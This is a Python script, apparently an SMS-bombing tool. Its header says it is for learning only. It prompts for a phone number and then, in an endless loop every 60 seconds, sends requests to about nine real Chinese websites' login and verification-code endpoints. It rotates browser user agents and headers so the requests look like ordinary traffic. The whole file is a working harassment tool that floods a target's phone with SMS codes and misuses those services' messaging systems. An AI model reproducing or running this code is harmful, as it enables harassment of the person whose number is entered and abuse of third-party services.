'''
本源码仅供学习参考！！
by hldj
'''

import requests
import json
import time
import hashlib
import uuid
import random

num=input("请输入手机号: ")

url1="https://passport.liblib.art/api/www/login/sendLoginPhoneCode"
url2="https://api.tuanziai.com/captcha/generate?checkUserExist=false&phone="
url3="https://tuifan.com/web.php/login/sendSms"
url4="https://www.aihuihua.com/user/api_sendMobileCode/"
url5="https://apis.youyan.xyz/user/mobile/send_sms_code/"
url6="https://api.tujie66.com/api/v1/mobile/code/"
url7="https://ptlogin.4399.com/ptlogin/sendPhoneLoginCode.do?phone="
url8="https://juheapi.hblll.com/base-service/common/dynCodeSend.do"
url9="http://mxdwl.sirenruanjian.com/kyhl-weixin-1.0/phonebindrecord/sendSms.do?mobile="#get/post
# url10="https://start.zhizaiqianli.top/api/cme/app/login/sendVerificationCode?mobile="#post
url11="https://game.guandanwang.com:4998/gameHttp/sendSMS"#1312耍大牌短信接口

data1 = {
    "phone":str(num)
}

data2 = {
    "mobile":str(num)#res5用的
}

data3 = {
    "PhoneNumbers":str(num)#1312用的
}

user_agents = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:90.0) Gecko/20100101 Firefox/90.0',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36'
    ]
    
    # 常见的Accept语言
accept_languages = [
        'zh-CN,zh;q=0.9,en;q=0.8',
        'en-US,en;q=0.9,zh-CN;q=0.8,zh;q=0.7',
        'zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2'
    ]


header1 = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Referer": "https://passport.liblib.art/login",
        "Origin": "https://passport.liblib.art"
}

header = {
        'User-Agent': random.choice(user_agents),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
        'Accept-Language': random.choice(accept_languages),
        'Accept-Encoding': 'gzip, deflate, br',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'Cache-Control': 'max-age=0',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'none',
        'Sec-Fetch-User': '?1',
    }


payload = {
        "credential": "+86"+str(num),
}
# res1=requests.post(url=url1,data=json.dumps(data1),headers=header1)

while(True):
    res1=requests.post(url=url1,data=json.dumps(data1),headers=header1)
    res2=requests.get(url=url2+str(num),headers=header)
    res3=requests.post(url=url3,data=json.dumps(data1),headers=header)
    res4=requests.get(url=url4+str(num),headers=header)
    res5=requests.post(url=url5,data=json.dumps(data2),headers=header)
    res6=requests.get(url=url6+str(num),headers=header)
    res7=requests.get(url=url7+str(num),headers=header)
    res9=requests.post(url=url9+str(num),headers=header)
    res11=requests.post(url=url11,data=data3,headers=header)

    if res1.status_code == 200:
        print("1发送成功 ")
    if res2.status_code == 200:
        print("2发送成功 ")
    if res3.status_code == 200:
        print("3发送成功 ")
    if res4.status_code == 200:
        print("4发送成功 ")
    if res5.status_code == 200:
        print("5发送成功 ")
    if res6.status_code == 200:
        print("6发送成功 ")
    if res7.status_code == 200:
        print("7发送成功 ")       
    if res9.status_code == 200:
        print("9发送成功 ")
    if res11.status_code == 200:
        print("11发送成功 ")

    print("------60秒后再发一次------")
    time.sleep(60)
